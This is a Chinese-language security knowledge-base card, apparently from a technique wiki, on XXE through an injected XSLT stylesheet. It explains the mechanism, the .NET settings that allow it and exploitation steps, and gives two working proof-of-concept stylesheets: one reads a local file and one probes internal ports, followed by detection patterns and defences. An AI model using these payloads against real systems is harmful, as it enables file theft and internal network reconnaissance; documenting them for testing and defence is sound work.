---
id: web-generic-xxe-xslt-stylesheet-external-entity-file-read-port-scan
title: XSLT 服务端注入中的 XXE：在注入的样式表里放 DOCTYPE 外部实体，file:// 有回显读文件、http:// 按解析错误差异探测内网端口
type: scenario
domain: web
path: web/generic/xxe
technique: xslt-stylesheet-xxe-entity-file-read-port-scan
tags:
- xslt
- xxe
- xml
- external-entity
- file-read
- port-scan
- ssrf
- injection
- dotnet
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1505
  verified_at: '2026-12-22T04:42:28+08:00'
  notes: 已对照原文核对：样式表 DOCTYPE 外部实体读文件（C:\secretfruit.txt）与 http 端口错误差异探测机制一致；system-property 厂商值表述已改为不写厂商名。
url: /docs/web/generic/xxe/web-generic-xxe-xslt-stylesheet-external-entity-file-read-port-scan/
draft: false
kb_aliases:
- XSLT XXE
- XSLT 注入读文件
- XSLT 外部实体端口扫描
- 样式表 DOCTYPE 外部实体
- XSLT 注入内网探测
- XSLT 样式表 SYSTEM 实体
---

## 一句话结论

当应用接受攻击者可控的 XSLT 样式表（上传 XSLT，或把用户输入拼进样式表）并以允许 DOCTYPE/外部实体的方式解析时，XSLT 本身也是 XML 文档：在样式表顶部声明 `<!DOCTYPE xsl:stylesheet [<!ENTITY ext_file SYSTEM "C:\secretfruit.txt">]>` 并在模板文本里引用 `&ext_file;`，解析器会把文件内容展开进转换结果回显；把实体 URI 换成 `http://内网IP:端口`，同一原语即可按连接/解析错误的差异做内网端口探测。

## 原理

- **XSLT 样式表就是 XML 文档**：XSLT 处理器读取样式表时走 XML 解析器，XML 的 DOCTYPE 与外部实体机制同样适用于样式表；凡是禁用了 DTD 处理（或未设置外部 resolver）的加固点不存在，但开源/企业组件里常有放宽的配置。
- **外部实体把文件读进结果**：在样式表 DOCTYPE 中声明 `<!ENTITY ext_file SYSTEM "C:\secretfruit.txt">`，模板内写 `Fruits &ext_file;:`，样式表被解析实体时把目标文件内容替换到该文本节点，`xsl:value-of` 再随转换结果输出，攻击者直接读到文件（示例输出 `Fruits Golden Apple:`）。
- **.NET System.Xml 的放宽配置**：`XslCompiledTransform.Load(XmlReader, XsltSettings, XmlResolver)` 由外部传入的 `XmlReaderSettings` 决定 DTD 处理；原文可复现应用显式设置了 `DtdProcessing = DtdProcessing.Parse` 并赋值 `XmlResolver = new XmlUrlResolver()`，同时对数据 XML 和 XSLT 样式表都使用该设置。.NET 4.0+ 的 `XmlReaderSettings` 默认是 `DtdProcessing.Prohibit`，因此该场景成立的前提是解析样式表的 reader 被放宽（或使用了 libxml 等默认允许外部实体的实现）。
- **SYSTEM URI 支持多协议**：除本地路径外，还可以是 UNC 路径（`\\servername\share\file`）或 URL（`http://servername/file`），可获取攻击者无法直接访问的内网 Web 页面/共享文件，也能以「服务端连接」触达其它主机。
- **端口探测靠错误差异**：实体 URI 指向 `http://172.16.132.1:25` 时，端口关闭返回连接被拒绝一类错误；改指 `http://172.16.132.1:1234` 时，端口开放返回截然不同的错误（原文截图对比），据此逐端口判断内网服务是否存活。
- **为什么成立**：这就是普通 XXE 的 XML 解析面换成了「XSLT 样式表解析」这一入口；解析器对样式表的信任与对普通 XML 相同，业务 sanity 之后开发者常只想着 XSLT 的功能，而忽略 XML 层的外部实体风险。

## 触发条件

- 应用把攻击者可控内容当 XSLT 样式表执行：允许上传任意 XSLT 文件，或把用户输入拼接进 XSLT 文档（使攻击者能向样式表写入内容）。
- 解析样式表的 XML 解析器允许 DOCTYPE 与外部实体并配置了外部解析器（.NET：`XmlReaderSettings.DtdProcessing = DtdProcessing.Parse` 且 `XmlResolver` 非 null；libxml 等实现默认即允许）。
- 注入位置能覆盖样式表顶部以插入 `<!DOCTYPE ...>`（若注入点在 `xsl:template` 中部，需先用 `xsl:include`/`xsl:import` 借外部样式表承载 DOCTYPE，见关联卡）。
- 转换结果或 XML 解析错误会回显给攻击者；目标进程对目标文件有读权限，探测端口时可从应用端发起连接。

## 利用步骤

1. 识别 XSLT 注入点：确认应用使用用户输入的 XSLT（上传样式表、模板参数拼接等）；用引号、尖括号等破坏 XML 语法，按报错判断是否进入样式表解析（与 XML 注入探测同思路）。
2. 可用 `system-property('xsl:vendor')`/`system-property('xsl:version')` 先判断处理器厂商与版本（不同实现返回各自的 vendor 标识，如 .NET System.Xml）。
3. 构造带外部实体的样式表：DOCTYPE 里用 `SYSTEM` 指向本地文件，模板中引用实体；提交后从转换结果读取文件内容。
4. 把实体 URI 换成内网地址与端口（`http://IP:PORT`）逐个提交，按返回错误/响应的差异判断端口开放（连接被拒 vs 开放端口的协议/解析错误）。
5. 需要读内网其它机器的文件/页面时，改用 UNC 路径或 URL 形式；也可借此触发解析器对攻击者可控地址的出网（验证可外连）。

## PoC

文件读取（原文样式表结构，输出 `Fruits Golden Apple:` 即文件内容）：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE dtd_sample[<!ENTITY ext_file SYSTEM "C:\secretfruit.txt">]>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/fruits">
    Fruits &ext_file;:
    <xsl:for-each select="fruit">
      - <xsl:value-of select="name"/>: <xsl:value-of select="description"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>
```

端口探测（把 SYSTEM URI 换成内网地址与端口，按错误差异判断开放）：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE dtd_sample[<!ENTITY ext_file SYSTEM "http://172.16.132.1:25">]>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/fruits">
    Fruits &ext_file;:
    <xsl:for-each select="fruit">
      - <xsl:value-of select="name"/>: <xsl:value-of select="description"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>
```

（原文将 `:25` 与 `:1234` 两个端口分别提交，应用返回的错误信息不同，据此判定前者关闭、后者开放。）

## 变体与关联

- 注入点位于 `xsl:template` 内部、无法在文档顶部放 DOCTYPE 时：用 `</xsl:template><xsl:include href="..."/><xsl:template name="a">` 加载攻击者控制的完整外部样式表，把本卡的 DOCTYPE 实体放进外部文件里执行，见 [[web-generic-xslt-include-import-mid-template-injection-bypass]]。
- 同一 XSLT 注入点的另一条读文件/SSRF 通道是 XSLT 1.0 的 `document()` 函数（只能读良构 XML 文档，且 .NET 需 `EnableDocumentFunction=true`），见 [[web-generic-xxe-xslt-document-function-file-read-ssrf-port-scan]]。
- 通用 XXE 端口探测的错误差异判断见 [[web-generic-xxe-external-entity-internal-port-scan]]；通用有回显 XXE 文件读取见 [[web-generic-xxe-inband-file-read-default-insecure]]。
- 同源的 XSLT 注入 RCE 形态（.NET 内嵌脚本 / Saxon 扩展函数）见 [[web-generic-xslt-injection-msxsl-script-csharp-embedded-rce]]、[[web-generic-xslt-injection-saxon-parser-enum-rce]]。
- 边界：样式表上文的 Billion Laughs（实体递归膨胀）属拒绝服务，不在本卡范围；.NET 下若 `XmlReaderSettings` 为默认（`DtdProcessing.Prohibit`）或 `XmlResolver = null`，DOCTYPE/外部实体不生效；若处理器只接受输入片段的 XML 数据而样式表固定可信，本入口也不成立。原文未给出受影响版本号。

## 检测与防御

- 检测：对 XSLT 注入面（上传样式表、样式表相关参数）匹配 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file:`、UNC 等特征；监控应用进程对非业务路径的读文件与异常内网连接/端口扫描；解析错误里出现外部 URI 时告警。
- 防御：解析样式表与数据 XML 时统一禁用 DTD（.NET：`DtdProcessing = DtdProcessing.Prohibit`、`XmlResolver = null`）；不要执行用户提供的 XSLT，优先「固定可信样式表 + 仅数据 XML」；对 .NET 使用 `XsltSettings.Default` 且不启用 `Document`/`Script`；服务端出站最小化，避免可任意连接内网；对上传文件做类型/内容校验并最小权限运行。
